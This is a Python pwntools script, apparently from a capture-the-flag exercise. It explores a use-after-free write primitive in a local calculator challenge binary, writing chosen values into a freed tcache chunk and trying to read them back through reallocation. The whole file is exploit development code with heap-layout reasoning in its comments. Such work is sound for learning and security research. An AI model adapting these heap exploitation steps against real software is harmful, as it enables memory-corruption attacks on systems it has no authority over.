#!/usr/bin/env python3
"""
Explore the WRITE primitive from UAF at offset 16+

Fresh "1+2+3" doesn't show UAF in result because:
1. Target "3" at index 1 (offset 16 in old vector)
2. After realloc, offset 16 has [0][0] (original uninitialized data)
3. Condition passes, evalAtom WRITES Int128("3") = 3 to offset 16
4. The written value is used, giving correct result

So we have arbitrary WRITE to offset 16 of freed chunk!
The value written is the evaluated RIGHT operand.

If RIGHT = some_number, we write Int128(some_number).

Can we control what value we write? Can we make it useful?
"""
from pwn import *

context.log_level = 'info'

def conn():
    return process('./calc/chall')

def send_expr(p, expr):
    p.recvuntil(b'Enter expression (or quit): ')
    p.sendline(expr.encode() if isinstance(expr, str) else expr)
    line = p.recvline()
    if b'Result = ' in line:
        result = line.split(b'Result = ')[1].strip()
        try:
            return int(result.decode())
        except:
            return result.decode()
    return None

def to_unsigned_128(val):
    if val < 0:
        return val + (1 << 128)
    return val

log.info("=== Testing WRITE primitive ===")

# The write happens at offset 16 of freed 0x30 chunk
# After write, chunk still has tcache metadata at offset 0
# The chunk will be reallocated when next 0x30-size alloc happens

# Question: What allocations use 0x30 size?
# - std::string with 17-24 chars
# - Vector cap=2 (32 bytes data = 0x30 chunk)
# - Map hash nodes (depends on key length)

p = conn()

# Step 1: Trigger write primitive
# "1+2+<PAYLOAD>" where PAYLOAD is our desired value
payload_value = 0xDEADBEEF  # Test value

log.info(f"[1] Triggering write with payload {hex(payload_value)}")

# Fresh expression: "1+2+<payload>"
# This will write Int128(payload_value) to offset 16 of freed 0x30 chunk
r = send_expr(p, f"1+2+{payload_value}")
expected = 1 + 2 + payload_value
log.info(f"Result: {r} (expected {expected})")

if r == expected:
    log.success("Write primitive worked (result is correct)")
    log.info(f"Wrote Int128({payload_value}) = {hex(payload_value)} to offset 16 of freed chunk")
else:
    log.warning(f"Unexpected result - something went wrong")

# Step 2: Now get a READ at the same chunk to verify
# If we can somehow read from the written location...

# The freed 0x30 chunk now has:
# - Offset 0-7: tcache next (mangled)
# - Offset 8-15: tcache key
# - Offset 16-23: 0xDEADBEEF (our write!)
# - Offset 24-31: 0 (high qword of Int128)

# Next 0x30 allocation will get this chunk
# If we can cause an allocation and then READ its contents...

log.info("\n[2] Attempting to trigger reallocation and read back")

# Add a string that's 17-24 chars to get 0x30 allocation
# Actually, expressions are processed, not stored as raw strings

# Let's try: pre-add "X" (single char), then "NEW+X"
# This creates entries and might reuse the 0x30 chunk

send_expr(p, "7")  # Short number, adds entry to vector

# Now do "1+2+7" - will "7" at index 2 or 3 reuse the 0x30 chunk?
r = send_expr(p, "A+7".replace("A", str(10000)))
log.info(f"'10000+7' = {r}")

# Try another pattern to trigger read from potential reused chunk
r = send_expr(p, "B+7".replace("B", str(20000)))
log.info(f"'20000+7' = {r}")

# Check if we can observe our written value
log.info("\n[3] Checking memo state with simple reads")
r = send_expr(p, f"{payload_value}")
log.info(f"Reading back {payload_value}: {r}")

p.interactive()
